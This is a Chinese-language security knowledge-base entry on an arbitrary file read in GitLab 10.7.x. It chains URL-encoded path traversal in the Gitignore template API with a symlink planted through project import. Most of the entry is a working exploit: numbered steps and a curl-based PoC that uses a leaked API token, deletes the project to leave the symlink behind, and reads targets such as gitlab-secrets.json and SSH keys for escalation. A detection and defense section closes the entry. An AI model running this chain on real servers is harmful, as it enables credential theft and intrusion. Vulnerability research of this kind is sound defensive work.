---
id: web-generic-file-inclusion-gitlab-gitignore-template-api-traversal-symlink-read
title: GitLab 10.7.x GitignoreTemplate API 模板名路径穿越：%2e%2e%2f 读取目录外文件，配合项目导入软链接读取任意文件
type: scenario
domain: web
path: web/generic/file-inclusion
technique: gitlab-gitignore-template-traversal-symlink-read
tags:
- gitlab
- arbitrary-file-read
- path-traversal
- symlink
- import-export
- api
- code-audit
cve: []
severity: high
confidence: medium
affected_versions: GitLab 10.7.x（原文确认版本 10.7.X；未给出精确修复版本）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T04:04:53+08:00'
  notes: 已对照原文与图01（本次补读）核对：10.7.X 版本判断、/api/v4/templates/gitignores/%2e%2e%2fPython%2ea 检测 payload、tar zcf vuln.tar.gz * 打包、POST /api/v3/projects/import 上传、GET /api/v4/projects/70/import 爆绝对路径、DELETE 项目后软链接留存、相对路径 %2e/%2f 编码后经 /api/v3/templates/gitignores/...%2ea 读取、404/500 等注意事项均与原文一致；图01 显示 uploads 下 .gitignore 软链接指向 /etc/hosts.allow、/var/opt/gitlab/.ssh/authorized_keys 等目标，支撑软链接读取链。修正：说明由“原文在 10.7.3 验证”改为“原文目标 10.7.X、给出 10.7.3 Docker 测试环境”。affected_versions 保留 10.7.x（原文确认 10.7.X，未给修复版本）；无 sources/source_url/文章ID；dedup top 为自身，CVE-2016-9086/2020-10977/commits API 卡入口不同；dup-scan 无本篇 pair。未验证点：原文无最终回显截图，未复跑。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-gitlab-gitignore-template-api-traversal-symlink-read/
draft: false
kb_aliases:
- GitLab GitignoreTemplate 路径穿越
- templates/gitignores 任意文件读取
- GitLab 10.7 任意文件读取
- import 软链接读取任意文件
- GitLab issue 54857
---

## 一句话结论

GitLab 10.7.x 的 Gitignore 模板 API（`/api/v4/templates/gitignores/<name>`）把模板名拼进文件路径时未正确阻止目录穿越，把 `<name>` 写成 URL 编码的 `%2e%2e%2f` 序列即可读取模板目录之外的文件；若要读取模板目录不可达的目标，可先用“项目导入”功能在 GitLab 的 `shared/tmp/project_exports/.../uploads/` 下放置一个指向目标文件的软链接（导入后删除项目软链接仍保留），再通过穿越路径读该软链接，实现任意文件读取。

## 原理

- **模板 API 拼接**：Gitignore 模板接口按名称去加载内置模板文件（`templates/gitignores/<name>` 一类路径）。请求参数只做了 URL 解码，没有把 `../` 规范化/限制在模板目录内，`%2e%2e%2f` 解码后成为 `../`，即可向上穿越。原文探测 payload：`/api/v4/templates/gitignores/%2e%2e%2fPython%2ea`。
- **为什么要配合软链接**：GitLab 进程对模板目录以外的多数敏感文件没有访问路径；但项目导入功能会把上传包解压到 `shared/tmp/project_exports/<...>/uploads/`，攻击者可在打包时放入指向目标文件的软链接（上传目录权限 555，导入/删除项目后软链接不会被清理）。随后用模板 API 从模板目录穿越到该 uploads 目录下的软链接，读取目标文件内容。
- **完整流程**（原文用泄露的 `PRIVATE-TOKEN` 调 API，避免后台留痕）：
  1. 构造含软链接的 tar 包（`tar zcf vuln.tar.gz *`，注意不能用 `./*`）；
  2. `POST /api/v3/projects/import` 上传并导入项目；
  3. `GET /api/v4/projects/<id>/import` 触发导入（错误信息可能暴露绝对路径，用于定位 uploads 真实路径）；
  4. `DELETE /api/v4/projects/<id>` 删除项目，软链接仍留在 `shared/tmp/project_exports/.../uploads/`；
  5. 用 `GET /api/v3/templates/gitignores/<穿越路径>%2ea` 读取软链接指向的任意文件。
- **行为特征**：不存在的文件返回 404；无权限文件（如 `/root/.bash_history`）返回 500 与 message；二进制文件返回 500；`project.json` 为空也可导入成功。
- **为什么成立**：API 层把用户输入当文件名拼接且未做 `realpath` 前缀校验，导入功能又允许攻击者把软链接放进服务端目录——两个功能各自“看似正常”，组合起来绕过了模板目录边界与文件权限假设。

## 触发条件

- 目标为 GitLab 10.7.x（原文确认 10.7.X；issue 54857 对应版本区间，原文未给精确修复版本）。
- 攻击者持有可用 API token（如从泄露的数据库备份中取得 `authentication_token`，见 [[web-generic-auth-gitlab-db-backup-authentication-token-api]]）或可未授权访问模板接口。
- 项目导入功能开启；攻击者可调用 import/import 状态/delete 项目接口。
- `shared/tmp/project_exports` 目录可写（导入流程默认），上传目录权限 555 使软链接不被清理。

## 利用步骤

1. 准备导出/导入包结构，放入指向目标文件的软链接（如 `host -> /etc/passwd` 或目标配置/密钥文件），`tar zcf vuln.tar.gz *` 打包。
2. 用 token 调 `POST /api/v3/projects/import` 上传 tar 包并导入项目，获得项目 id。
3. 调 `GET /api/v4/projects/<id>/import` 触发导入，从报错/响应获取绝对路径，拼出 uploads 目录真实路径。
4. `DELETE /api/v4/projects/<id>` 删除项目（软链接保留在 `shared/tmp/project_exports/<...>/uploads/`）。
5. 计算从模板目录到 uploads 软链接的相对路径，把 `.` 换成 `%2e`、`/` 换成 `%2f`，请求 `GET /api/v3/templates/gitignores/<编码路径>%2ea`，响应即目标文件内容。
6. 依次读取 `/etc/gitlab/gitlab.rb`、`gitlab-secrets.json`、数据库配置、SSH 私钥等，为后续提权/横向取凭据。

## PoC

```bash
# 1) 打包（在含软链接的目录内）
tar zcf vuln.tar.gz *

# 2) 通过 API 导入项目（token 来自泄露备份）
curl --request POST --header "PRIVATE-TOKEN: <token>" \
  --form "path=project" --form "file=@./vuln.tar.gz" \
  http://target/api/v3/projects/import

# 3) 触发导入（可能回显绝对路径）
curl --header "PRIVATE-TOKEN: <token>" http://target/api/v4/projects/<id>/import

# 4) 删除项目，保留软链接
curl --request DELETE --header "PRIVATE-TOKEN: <token>" http://target/api/v4/projects/<id>

# 5) 穿越读取
PAYLOAD=$(echo "../../../public/uploads/../shared/tmp/project_exports/test1/33333/<hash>/uploads/<link>" | sed 's|\.|%2e|g' | sed 's|\/|%2f|g')
curl "http://target/api/v3/templates/gitignores/$PAYLOAD%2ea" | jq
```

说明：原文目标版本为 GitLab 10.7.X，并给出 gitlab/gitlab-ce:10.7.3-ce.0 的 Docker 本地测试环境及上述 API 调用与注意事项；未展示最终回显截图，confidence 标 medium。

## 变体与关联

- 变体：软链接目标可直接指向 GitLab 配置文件/密钥；若模板接口无需 token，则可无凭据读取。
- 关联：[[web-generic-gitlab-cve-2016-9086-import-symlink-arbitrary-file-read]]（同用项目导入软链接但通过 VERSION/project.json 解析错误回显读取，版本 8.9-8.13）；[[web-generic-gitlab-cve-2020-10977-issue-attachment-path-traversal-file-read]]（Issue 附件路径穿越）；[[web-generic-file-inclusion-gitlab-commits-api-file-path-unauth-read]]（commits API 未授权读文件）。
- 关联利用：[[web-generic-gitlab-import-symlink-newline-file-overwrite-authorized-keys]]（同一套导入软链接思路用于任意文件覆盖 → authorized_keys 后门）。
- 边界：版本已修复穿越/拒绝软链接、导入功能关闭、无可用 token 且接口需认证时失效。

## 检测与防御

- 检测：请求 `/api/v*/templates/gitignores/*` 中出现 `%2e`/`%2f`/`..`；项目导入短时间多次失败、导入包内含软链接；`shared/tmp/project_exports` 出现指向系统路径的软链接。
- 防御：升级 GitLab；模板名做白名单并与模板目录 `realpath` 比对；导入解压拒绝符号链接/硬链接并校验条目路径；限制项目导入权限；及时清理 project_exports 临时目录。
